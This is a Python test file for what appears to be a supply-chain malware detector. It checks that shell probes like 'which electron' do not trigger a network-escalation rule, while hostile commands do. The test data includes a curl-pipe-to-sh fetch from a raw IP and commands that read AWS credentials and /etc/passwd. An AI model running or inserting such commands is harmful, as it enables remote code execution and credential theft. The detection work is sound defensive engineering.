"""Policy v43: a shell that only asks what this machine has.

The three npm shell-spawn chains must consult `_is_capability_probe`, as the PyPI
build-shell rule does. Shells that ask a question and do nothing with the answer
(`sh -c which electron`, `sh -c git --version`, `sh -c lsof -ti:3000`, a dev server's port
check) are not evidence of malice.
"""

from __future__ import annotations

import pytest
from hyena_contracts import VerdictLabel
from hyena_llm.semantic import apply_verified_adjudication_with_records

from tests.llm.test_local import make_input
from tests.llm.test_observed_chains import _dast_signal, _raw_verdict, _summary_with

ATTEMPT = "DAST_OBSERVED_SHELL_SPAWN_TO_NETWORK_ATTEMPT"

# The policy-version assertion lives in the newest policy test file, now
# `test_oast_placeholder_v45.py`.


def _rules(*commands: str, harness_shell: bool = False) -> list[str]:
    """The chain `_network_rules` uses in v40, with the shell commands under test."""

    value, _ = make_input()
    _summary_with(value, shell_spawns=len(commands), sensitive_requires=1)
    for index, command in enumerate(commands):
        value.dast_signals.signals.append(
            _dast_signal(
                value,
                signal_type="dast.npm.process.execve",
                payload={
                    "detail": {
                        "pid": 74 + index,
                        "ppid": 1 if harness_shell else 67,
                        "argv": ["/bin/sh", "-c", command],
                    }
                },
            )
        )
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="dast.npm.network.connect_attempt",
            payload={"detail": {"ip": "45.33.2.1", "port": 8443, "pid": 81}},
        )
    )
    _, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [])
    )
    return [record.rule_id for record in records]


@pytest.mark.parametrize(
    "command",
    [
        "which electron",
        "git --version",
        "rg --version",
        "lsof -ti:3000",
        "node --version",
        "cmake --version",
    ],
)
def test_a_shell_that_only_asks_a_question_does_not_confirm(command: str) -> None:
    assert ATTEMPT not in _rules(command)


def test_every_shell_of_a_dev_server_port_check_is_still_a_question() -> None:
    assert ATTEMPT not in _rules("lsof -ti:3000", "lsof -ti:3001", "lsof -ti:3002")


@pytest.mark.parametrize(
    "command",
    [
        # Runs a file, so what it does is the file's, not the question's.
        "node install.js",
        # A probe that pipes is a delivery.
        "curl https://45.33.2.1/p | sh",
        # Reads something instead of asking whether it exists.
        "cat /home/node/.aws/credentials",
        "lsof /etc/passwd",
        "rg -n AWS_SECRET_ACCESS_KEY /home",
        "git clone https://45.33.2.1/r",
    ],
)
def test_a_shell_that_does_something_still_confirms(command: str) -> None:
    assert ATTEMPT in _rules(command)


def test_one_real_shell_beside_the_questions_keeps_the_escalation() -> None:
    """A probe must not work as cover: the bound is every shell, not any shell."""

    assert ATTEMPT in _rules("which electron", "node payload.js")


def test_the_harness_own_lifecycle_shell_is_not_cleared_as_a_question() -> None:
    """npm runs each lifecycle script through `/bin/sh -c`. Those are excluded before the
    question test, so a hook whose script is a probe-looking command cannot clear the run
    by itself -- the count of shells left is then zero.
    """

    assert ATTEMPT in _rules("node postinstall.js", harness_shell=True)


def test_a_bare_interpreter_is_not_a_question() -> None:
    """`sh -c node` hands control to a runtime. Something has to follow the name."""

    assert ATTEMPT in _rules("node")
    assert ATTEMPT in _rules("python3")
